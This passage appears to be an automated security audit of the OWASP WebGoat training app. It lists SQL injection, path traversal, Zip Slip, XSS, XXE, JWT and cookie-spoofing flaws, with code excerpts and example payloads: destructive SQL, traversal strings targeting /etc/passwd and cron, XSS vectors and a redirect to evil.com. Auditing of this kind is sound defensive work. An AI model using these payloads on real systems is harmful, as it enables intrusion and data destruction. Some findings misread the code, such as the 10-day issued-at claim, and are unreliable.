.setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
```
- **Explanation**: The `setIssuedAt` is set to 10 days in the future (`System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)`). This makes the token appear to be issued in the future, which can bypass expiration checks in some JWT libraries that validate `nbf` (not-before) or `iat` (issued-at) claims. While jjwt may not enforce this by default, this is a logic error that could cause tokens to be considered valid indefinitely or cause unexpected behavior in downstream systems that rely on `iat` for freshness checks. An attacker could exploit this to keep a stolen token valid beyond its intended lifetime.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded JWT signing secret (weak secret key)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-321 (Use of Hard-coded Cryptographic Key)
- **Evidence**:
```java
public static final String[] SECRETS = {
  "victory", "business", "available", "shipping", "washington"
};
public static final String JWT_SECRET =
    TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The JWT signing secret is chosen from a hardcoded list of only 5 common words. An attacker can trivially brute-force the secret by trying each of these 5 words (base64-encoded) against a captured token from `/JWT/secret/gettoken`. Once the secret is known, the attacker can forge arbitrary JWTs with any claims (e.g., `username=WebGoat`) and pass the authentication check in the `/JWT/secret` endpoint. This is a deliberate training vulnerability, but in a real application it would allow full authentication bypass and privilege escalation. The use of `Random` (not cryptographically secure) and a tiny keyspace makes the secret effectively guessable.

### [MEDIUM] Use of weak cryptographic algorithm (HS256 with short secret)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:55`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```java
.signWith(SignatureAlgorithm.HS256, JWT_SECRET)
```
- **Explanation**: HS256 (HMAC-SHA256) is used with a secret that is only a base64-encoded common word (e.g., "victory" → `dmljdG9yeQ==`). The effective entropy of the secret is extremely low (less than 20 bits), making it feasible to brute-force offline. An attacker who obtains one valid token can try all possible secrets from the hardcoded list (or a dictionary) to recover the key and then forge tokens. This is a direct consequence of the weak secret and should be flagged as a cryptographic weakness.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [HIGH] JWT Secret Hardcoded in Source Code
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```java
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The JWT signing secret is hardcoded as the base64-encoded string "victory". An attacker who knows this secret can forge arbitrary JWT tokens. Since the `resetVotes` endpoint (line 192-213) checks the `admin` claim in the token, an attacker can craft a token with `"admin": "true"` and call `POST /JWT/votings` to reset all votes. Additionally, the attacker can forge tokens for any valid user (Tom, Jerry, or Sylvester) to bypass authentication on the voting endpoints. This is a critical flaw because the secret is publicly visible in the source code and can be trivially extracted.

### [MEDIUM] JWT Algorithm Confusion / Weak Signature Algorithm
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:141,177,200`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```java
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(accessToken);
```
- **Explanation**: The JWT parser uses `setSigningKey()` without specifying a required algorithm. This allows an attacker to perform an algorithm confusion attack by sending a token signed with the `none` algorithm or by using HMAC with the public key as the secret. Since the secret is hardcoded and known, an attacker can craft a token with `alg: "none"` and no signature, or sign with HS256 using the known secret, to bypass authentication. This is particularly dangerous because the `resetVotes` endpoint trusts the `admin` claim without verifying the token's integrity properly.

### [MEDIUM] Insecure JWT Claim Validation (Missing Expiration Check)
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:112,141,177,200`
- **CWE**: CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
```
- **Explanation**: The JWT token is created with an `issuedAt` date set 10 days in the future, but no expiration (`exp`) claim is set. The parser does not validate token expiration. This means tokens are valid indefinitely, allowing an attacker who obtains a valid token to use it forever. Combined with the hardcoded secret, an attacker can create tokens that never expire, maintaining persistent unauthorized access to the voting and reset endpoints.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header used in database query
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value from the JWT header is concatenated directly into a SQL query without parameterization. An attacker can craft a JWT with a malicious `kid` header (e.g., `' OR '1'='1`) to inject arbitrary SQL. This allows the attacker to manipulate the query result, potentially retrieving any key from the `jwt_keys` table or bypassing the intended key lookup. Combined with the ability to control the JWT signing key (via the resolver returning attacker-controlled data), this can lead to forging valid tokens and impersonating the `Tom` user to pass the assignment. The SQL error message is also returned to the user (line 88), aiding further exploitation.

### [MEDIUM] JWT Signing Key Confusion / Algorithm Confusion
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:64-86`
- **CWE**: CWE-347
- **Evidence**:
```java
Jwt jwt =
    Jwts.parser()
        .setSigningKeyResolver(
            new SigningKeyResolverAdapter() {
              @Override
              public byte[] resolveSigningKeyBytes(JwsHeader header, Claims claims) {
                final String kid = (String) header.get("kid");
                // ... returns key from DB based on kid
```
- **Explanation**: The parser uses a `SigningKeyResolver` that dynamically resolves the verification key based on the attacker-controlled `kid` header. The `jjwt` library (version used here) does not enforce a specific algorithm when using a key resolver, allowing an attacker to specify `alg: "none"` or use HMAC with a key they control (e.g., by injecting a `kid` that returns a known key). This enables forging a valid JWT with the `username` claim set to `Tom`, bypassing authentication and achieving the assignment's success condition. The lack of algorithm restriction and reliance on user-controlled key selection is a known JWT vulnerability.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [HIGH] Sensitive Information Leakage via Logging
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532 (Insertion of Sensitive Information into Log File)
- **Evidence**:
```java
log.info(
    "Password for Admin: {}",
    Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The application logs the admin password (Base64-encoded) to the application log file at startup. An attacker who can access the log files (e.g., via log file disclosure, log aggregation systems, or other log-related vulnerabilities) can decode the Base64 value and obtain the admin password. This directly compromises the authentication mechanism of the `/LogSpoofing/log-bleeding` endpoint, allowing full account takeover. The password is generated randomly but is exposed in plaintext-equivalent form in logs, making it trivially recoverable.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Log Injection / Log Spoofing via CRLF in username parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-117
- **Evidence**:
```java
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
    return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
    return success(this).output(username).build();
}
```
- **Explanation**: The code only replaces `\n` (newline) with `<br/>` but does not handle carriage return (`\r`). An attacker can inject `\r` characters to perform log injection/spoofing. For example, sending `username=admin\r\n[FAKE LOG ENTRY]` would allow the attacker to inject arbitrary content into application logs. Additionally, the check `username.indexOf("<br/>") < username.indexOf("admin")` can be bypassed by placing `admin` before the injected content. The application is a deliberately vulnerable WebGoat lesson, but the vulnerability is real: the incomplete CRLF sanitization (only `\n` is replaced, not `\r`) allows log spoofing attacks that could mislead security auditors or poison log-based monitoring systems.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [MEDIUM] Use of static, predictable salt in password hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-39`
- **CWE**: CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```java
protected String genUserHash(String username, String password, String passwordSalt)
    throws Exception {
  MessageDigest md = MessageDigest.getInstance("SHA-256");
  // salting is good, but static & too predictable ... short too for a salt
  String salted = password + passwordSalt + username;
  // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
  byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
  return Base64.getEncoder().encodeToString(hash);
}
```
- **Explanation**: The code uses SHA-256 with a salt that is static and predictable (as acknowledged in the comment). The salt is concatenated with the password and username, and the resulting hash is exposed via the `getUserHash()` getter. An attacker who obtains this hash can perform offline dictionary/brute-force attacks more easily because:
  1. The salt is the same for all users (no per-user uniqueness).
  2. The salt is short and predictable, reducing the entropy added to the password.
  3. SHA-256 is a fast hash, not designed for password storage (should use bcrypt/scrypt/Argon2).
  
  If this hash is exposed to non-admin users (e.g., through an API endpoint), it could allow an attacker to recover passwords and then impersonate other users. Even if only admins see it, the weak hashing scheme undermines password security if the database is compromised.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [HIGH] Hardcoded cryptographic salt constants
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-798 (Use of Hard-coded Credentials) / CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```java
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The class exposes hardcoded salt values used for password hashing in the lesson. An attacker who reads the source code (or decompiles the application) can obtain these salts and perform offline dictionary/rainbow-table attacks against any password hashes generated with them. Since the salts are static and predictable, they defeat the purpose of salting, allowing precomputed hash tables to be reused. This is a deliberate insecure design in the WebGoat training application, but it represents a real cryptographic weakness that would be critical in a production system. The impact is full compromise of any user accounts whose passwords are hashed with these salts.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing Function-Level Access Control on User Creation Endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-94`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  } catch (Exception ex) {
    log.error("Error creating new User", ex);
    return null;
  }
}
```
- **Explanation**: The `addUser` endpoint is mapped to both `access-control/users` and `access-control/users-admin-fix` paths. While the GET endpoint for `users-admin-fix` checks if the current user is an admin, the POST endpoint has no authorization check whatsoever. Any unauthenticated or non-admin user can send a POST request to either path with a JSON body containing arbitrary user data (including setting `admin=true` or `password` fields) and create a new user with elevated privileges. This allows an attacker to create an admin account and gain full access to the application. The endpoint also accepts arbitrary user objects without validation, enabling privilege escalation through crafted JSON payloads.

### [MEDIUM] Information Disclosure via Unauthenticated User Listing
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:50-59`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
@GetMapping(
    path = {"access-control/users"},
    consumes = "application/json")
@ResponseBody
public ResponseEntity<List<DisplayUser>> usersService() {
  return ResponseEntity.ok(
      userRepository.findAllUsers().stream()
          .map(user -> new DisplayUser(user, PASSWORD_SALT_SIMPLE))
          .collect(Collectors.toList()));
}
```
- **Explanation**: The `usersService` endpoint at `access-control/users` with `application/json` content type returns a list of all users without any authentication or authorization check. While the `DisplayUser` class may mask the actual password, it still exposes usernames, email addresses, and other user metadata to any unauthenticated caller. This information can be used for targeted phishing attacks, credential stuffing, or to enumerate valid usernames for further attacks. The endpoint is accessible without any session or role validation, violating the principle of least privilege.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect via unvalidated `url` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```java
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The `url` request parameter is concatenated directly into a Spring `redirect:` view without any validation or allowlist. An attacker can craft a link such as `https://victim/OpenRedirect/realRedirect?url=https://evil.com` which will issue a 302 redirect to an arbitrary external domain. This enables phishing attacks (the victim trusts the legitimate WebGoat domain), credential theft, or malware distribution. The comment confirms the vulnerability is intentional, but it remains a real security weakness in the application.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal via Unsanitized File Upload Filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39-44`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The `uploadFileHandler` method passes the uploaded `MultipartFile` directly to `super.execute()` without any validation of the file's original filename. The `ProfileUploadBase` class (not shown) likely constructs the destination path using the original filename from the `MultipartFile`. An attacker can craft a filename containing path traversal sequences (e.g., `../../../../etc/cron.d/backdoor` or `..%2f..%2f...`) to write files outside the intended upload directory. This can lead to arbitrary file write on the server, potentially enabling remote code execution (e.g., writing a JSP/webshell into a web-accessible directory) or overwriting critical system files. The `fullName` parameter is also passed unsanitized and may be used in path construction, further expanding the attack surface.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal via Unsanitized Filename in File Upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is user-controlled and is used directly to construct a `File` object without any sanitization or validation. An attacker can supply a filename containing path traversal sequences (e.g., `../../../../etc/cron.d/backdoor` or `..%2f..%2f...`) to write arbitrary content to arbitrary locations on the filesystem. The `attemptWasMade()` check only verifies the canonical path after the file is already written, so the malicious write occurs before any validation. This allows an attacker to overwrite critical system files, plant web shells, or modify application configuration, leading to remote code execution or complete system compromise. The vulnerability is exploitable because the `fullName` comes directly from the HTTP request without any filtering (e.g., no `FilenameUtils.getName()` or path normalization is applied before file creation).

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Path Traversal via Insufficient Sanitization
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The code attempts to prevent path traversal by removing all occurrences of `../` from the `fullName` parameter. However, this sanitization is insufficient because:
  1. It only removes the exact string `../` but does not handle URL-encoded variants like `%2e%2e%2f` or `..%2f`, which the web server may decode before passing to the application.
  2. It does not handle absolute paths (e.g., `/etc/passwd`) or Windows-style traversal (e.g., `..\`).
  3. The replacement is not recursive — if the input contains nested traversal like `....//` (which becomes `../` after one replacement), the resulting string may still contain traversal sequences.
  
  An attacker can exploit this by sending a `fullName` parameter such as `....//....//....//etc/passwd` (which after the single `../` replacement becomes `../../../../etc/passwd`) or by using URL-encoded traversal sequences. This allows writing files outside the intended upload directory, potentially overwriting sensitive files or achieving arbitrary file write on the server.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal leading to arbitrary file disclosure
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:99-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The `id` request parameter is concatenated directly into a `File` path without sanitization. Although the code checks the query string for `..` and `/` at line 94, this check is insufficient because:
  1. It only checks the raw query string, not the decoded parameter value. An attacker can URL-encode traversal sequences (e.g., `%2e%2e%2f`) to bypass the filter.
  2. The check is case-sensitive and does not block backslashes (`\`) on Windows systems.
  3. The check only looks for `..` and `/` in the query string, but the parameter value is later appended with `.jpg`, so an attacker can use null-byte injection or other tricks to bypass the extension check.
  
  By sending a request like `/PathTraversal/random-picture?id=..%2f..%2f..%2f..%2fetc%2fpasswd`, the attacker can read arbitrary files from the server filesystem. The response will return the file contents (base64-encoded for existing files, or raw bytes for the secret file). This allows an attacker to read sensitive files such as configuration files, credentials, or the `path-traversal-secret.jpg` file created in `initAssignment()`.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip path traversal during ZIP extraction
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory)
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The code extracts ZIP entries using `e.getName()` directly as a path component without validating that the entry name does not contain path traversal sequences (e.g., `../`). An attacker can craft a ZIP file containing entries like `../../../../etc/cron.d/backdoor` or `../../../../tmp/evil.sh`. During extraction, `new File(tmpZipDirectory, e.getName())` resolves the path outside the intended temporary directory, allowing arbitrary file write on the server. Combined with the `REPLACE_EXISTING` option, this can overwrite existing files (e.g., application configs, web shells, or user profile images) leading to remote code execution or data corruption. The vulnerability is exploitable by any authenticated user who can upload a ZIP file to the `/PathTraversal/zip-slip` endpoint.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [MEDIUM] Insecure cookie authentication logic allows privilege escalation via cookie manipulation
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:87-106`
- **CWE**: CWE-565 (Reliance on Cookies without Validation and Integrity Checking)
- **Evidence**:
```java
private AttackResult cookieLoginFlow(String cookieValue) {
    String cookieUsername;
    try {
      cookieUsername = EncDec.decode(cookieValue).toLowerCase();
    } catch (Exception e) {
      // for providing some instructive guidance, we won't return 4xx error here
      return failed(this).output(e.getMessage()).build();
    }
    if (users.containsKey(cookieUsername)) {
      if (cookieUsername.equals(ATTACK_USERNAME)) {
        return success(this).build();
      }
      return failed(this)
          .feedback("spoofcookie.cookie-login")
          .output(String.format(COOKIE_INFO, cookieUsername, cookieValue))
          .build();
    }

    return failed(this).feedback("spoofcookie.wrong-cookie").build();
  }
```
- **Explanation**: The application trusts the `spoof_auth` cookie value entirely for authentication. The cookie is only encoded (not encrypted or signed) using `EncDec.encode()`, which is a reversible encoding scheme. An attacker can decode the cookie value, modify the username to "tom" (the `ATTACK_USERNAME`), re-encode it, and set it as their cookie. When the `cookieLoginFlow` method is invoked, it will decode the cookie, see the username "tom", and return a success result, bypassing the need for valid credentials. This is a deliberate vulnerability in the WebGoat training application, but it represents a real authentication bypass flaw where the server fails to validate the integrity and authenticity of the authentication cookie. The impact is that any user can impersonate the "tom" user and gain access to the protected resource without knowing the password.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [HIGH] Hardcoded static salt and weak reversible encoding used for authentication cookies
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:16`
- **CWE**: CWE-327 (Use of a Broken or Risky Cryptographic Algorithm)
- **Evidence**:
```java
private static final String SALT = RandomStringUtils.randomAlphabetic(10);
...
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The "encoding" scheme is a deterministic, reversible obfuscation (lowercase + static salt, string reversal, hex, then base64) with no cryptographic key or randomness. The salt is generated once at class load and shared across all users, so it is effectively a hardcoded constant. An attacker who obtains one valid encoded cookie can trivially reverse the process (base64 decode → hex decode → reverse → strip salt) to recover the plaintext value and the salt. With the salt known, the attacker can forge arbitrary valid cookies for any user (e.g., by encoding a different username), leading to authentication bypass and session spoofing. This is a deliberate lesson weakness, but it is a real vulnerability in the context of cookie-based authentication.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection in user-supplied query parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
```
- **Explanation**: The `accountName` parameter is taken directly from the HTTP request parameter `userid_6a` (line 44) and concatenated into a SQL query without any parameterization or sanitization. The `unionQueryChecker` (line 65) only checks for the presence of "UNION" but does not prevent other injection payloads (e.g., `' OR '1'='1`, `'; DROP TABLE...`, or stacked queries). An attacker can inject arbitrary SQL by submitting a crafted `userid_6a` value, allowing them to read, modify, or delete data in the database, bypass authentication, or execute administrative operations. The query is executed via `statement.executeQuery(query)` on line 72, and the results are reflected back to the user, confirming the injection is exploitable.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection in query parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action` request parameter is concatenated directly into a SQL query without any sanitization or parameterization. An attacker can inject arbitrary SQL by sending a crafted `action_string` parameter (e.g., `' OR '1'='1` or `'; DROP TABLE access_log;--`). This allows unauthorized data access, data modification, or denial of service. The endpoint is publicly accessible via `POST /SqlInjection/attack10`, and the injected SQL is executed with the database connection's privileges.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation in PreparedStatement query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
...
PreparedStatement query = connection.prepareStatement(queryString, ...);
query.setInt(1, count);
```
- **Explanation**: The `accountName` parameter (bound to the `userid` request parameter) is directly concatenated into the SQL query string, while only the `login_count` parameter is safely bound via `setInt()`. An attacker can inject arbitrary SQL by sending a crafted `userid` value (e.g., `1 OR 1=1` or `' OR '1'='1`). This allows the attacker to bypass authentication, retrieve unauthorized data, or modify/delete database records. The application is a deliberately vulnerable WebGoat lesson, but the vulnerability is real and exploitable in this code path.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [CRITICAL] SQL Injection in employee query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```java
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL query without any sanitization or parameterization. An attacker can inject arbitrary SQL by submitting crafted values (e.g., `name=' OR '1'='1`). This allows bypassing authentication, extracting sensitive data from the `employees` table, or potentially modifying/deleting data depending on database permissions. The endpoint is publicly accessible via `POST /SqlInjection/attack8`.

### [HIGH] SQL Injection in log function
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:131-145`
- **CWE**: CWE-89
- **Evidence**:
```java
public static void log(Connection connection, String action) {
  action = action.replace('\'', '"');
  ...
  String logQuery =
      "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
  ...
  statement.executeUpdate(logQuery);
}
```
- **Explanation**: The `log` method builds an `INSERT` statement by concatenating the `action` parameter (which originates from the user-controlled `name` and `auth_tan` parameters via the `query` string) into the SQL query. Although single quotes are replaced with double quotes, this is insufficient to prevent injection—attackers can use double quotes, backslashes, or other SQL syntax to break out of the string context. This can lead to unauthorized writes to the `access_log` table or other database manipulation. The function is called with the unsanitized query string at line 61.

### [MEDIUM] Reflected XSS via error messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:87-96`
- **CWE**: CWE-79
- **Evidence**:
```java
} catch (SQLException e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
}
...
} catch (Exception e) {
  return failed(this)
      .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
      .build();
}
```
- **Explanation**: SQL exception messages often include portions of the injected query (e.g., database error messages that echo the malformed SQL). Since the user-controlled `name` and `auth_tan` parameters are embedded in the query, an attacker can craft input that causes the database error message to contain HTML/JavaScript. This error message is then inserted into the response without HTML encoding, leading to reflected XSS. An attacker could steal session cookies or perform actions on behalf of the victim.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [CRITICAL] SQL Injection in employee query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL query without any sanitization or parameterization. An attacker can inject arbitrary SQL by crafting input such as `name=' OR '1'='1` or using stacked queries. Since the statement is executed with `CONCUR_UPDATABLE` and `TYPE_SCROLL_SENSITIVE`, the attacker can modify data in the `employees` table (e.g., update salaries) to satisfy the lesson's success condition, or perform other destructive operations. This is a classic SQL injection vulnerability that allows full database compromise, data exfiltration, and data manipulation.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [CRITICAL] Insecure Deserialization via XStream (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream();
xstream.setClassLoader(Contact.class.getClassLoader());
xstream.alias("contact", ContactImpl.class);
xstream.ignoreUnknownElements();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: The application deserializes user-controlled XML payloads using XStream without any security configuration (e.g., no whitelist/blacklist of allowed classes, no custom converters, no `XStream.setupDefaultSecurity()`). XStream is known to be vulnerable to multiple critical deserialization attacks (CVE-2013-7285, CVE-2016-3674, CVE-2020-26217, etc.) that allow remote code execution by crafting XML that instantiates dangerous gadget classes (e.g., `java.beans.EventHandler`, `javax.script.ScriptEngineManager`, or `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`). An attacker can send a malicious XML payload to the `/VulnerableComponents/attack1` endpoint and achieve arbitrary command execution on the server. The input sanitization (removing `+`, newlines, and spaces) is insufficient to prevent these attacks. The code even references the known CVE-2013-7285 exploit in a comment, confirming the vulnerability is intentionally present.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected Cross-Site Scripting (XSS) via unsanitized user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```java
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The `field1` request parameter is concatenated directly into an HTML string without any encoding or sanitization, and the resulting `cart` string is returned in the `AttackResult` output. Although the code checks `field1` against `XSS_PATTERN` (which only matches `<script>alert(...)</script>` or `<script>console.log(...)</script>`), an attacker can bypass this filter using other XSS vectors such as `<img src=x onerror=alert(1)>`, `<svg onload=alert(1)>`, or event handler attributes. When the response is rendered in the victim's browser, the injected script executes, allowing theft of session cookies, account takeover, or other client-side attacks. The filter is also case-insensitive but does not account for obfuscation (e.g., mixed case, HTML entities, or alternate script tags).

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) Injection via Unrestricted XML Parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
